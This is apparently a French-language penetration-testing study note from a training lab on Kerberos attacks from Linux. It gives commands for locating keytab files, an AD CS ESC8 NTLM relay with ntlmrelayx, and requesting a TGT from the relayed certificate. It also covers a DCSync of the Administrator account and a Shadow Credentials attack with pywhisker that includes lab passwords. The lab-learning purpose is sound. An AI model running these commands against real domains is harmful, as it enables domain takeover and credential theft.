---
title: "Pass The ticket from Linux"
date: 2026-11-23T10:00:00+01:00
draft: false
tags: ["pentest", "CPTS"]
categories: ["Pentest"]
summary: "Windows et Linux utilisent le même processus pour demander un Ticket d'Octroi de Ticket (TGT) et un Ticket de Service (TGS)."
showToc: true
tocOpen: true
---

### Kerberos sous Linux 

Windows et Linux utilisent le même processus pour demander un Ticket d'Octroi de Ticket (TGT) et un Ticket de Service (TGS). 

realm - Vérifier si la machine Linux est jointe au domaine

```
realm list
```


Trouver des fichiers KeyTab

```
find / -name *keytab* -ls 2>/dev/null
```



### Pass the Certificate

Fait référence à la technique consistant à utiliser des certificats X.509 pour obtenir des Tickets d'Octroi de Ticket (TGT)

#### Attaque par relais NTLM sur AD CS (ESC8)

est une attaque par relais NTLM (NTLM relay attack) ciblant un point de terminaison HTTP d'AD CS. AD CS prend en charge plusieurs méthodes d'inscription, y compris l'inscription web (web enrollment), qui s'effectue par défaut via HTTP. Une autorité de certification (certificate authority) configurée pour autoriser l'inscription web héberge généralement l'application suivante à l'adresse /CertSrv :

Les attaquants peuvent utiliser ntlmrelayx d'Impacket pour écouter les connexions entrantes et les relayer vers le service d'inscription web à l'aide de la commande suivante :

```
impacket-ntlmrelayx -t http://10.129.234.110/certsrv/certfnsh.asp --adcs -smb2support --template KerberosAuthentication
```

https://github.com/ly4k/Certipy

Une façon de le faire est d'utiliser gettgtpkinit.py.

```
git clone https://github.com/dirkjanm/PKINITtools.git && cd PKINITtools
python3 -m venv .venv
source .venv/bin/activate
pip3 install -r requirements.txt

```

```
python3 gettgtpkinit.py -cert-pfx ../krbrelayx/DC01\$.pfx -dc-ip 10.129.234.109 'inlanefreight.local/dc01$' /tmp/dc.ccache
```


DCSync

```
export KRB5CCNAME=/tmp/dc.ccache
impacket-secretsdump -k -no-pass -dc-ip 10.129.234.109 -just-dc-user Administrator 'INLANEFREIGHT.LOCAL/DC01$'@DC01.INLANEFREIGHT.LOCAL
```

### Identifiants Fantômes (Shadow Credentials) (msDS-KeyCredentialLink)

Les Identifiants Fantômes (Shadow Credentials) font référence à une attaque Active Directory qui abuse de l'attribut msDS-KeyCredentialLink d'un utilisateur victime. 

Nous pouvons utiliser pywhisker pour effectuer cette attaque depuis un système Linux. 

```
pywhisker --dc-ip 10.129.234.109 -d INLANEFREIGHT.LOCAL -u wwhite -p 'package5shores_topher1' --target jpinkman --action add
```

```
python3 gettgtpkinit.py -cert-pfx ../eFUVVTPf.pfx -pfx-pass 'bmRH4LK7UwPrAOfvIx6W' -dc-ip 10.129.234.109 INLANEFREIGHT.LOCAL/jpinkman /tmp/jpinkman.ccache
```



https://offsec.almond.consulting/authenticating-with-certificates-when-pkinit-is-not-supported.html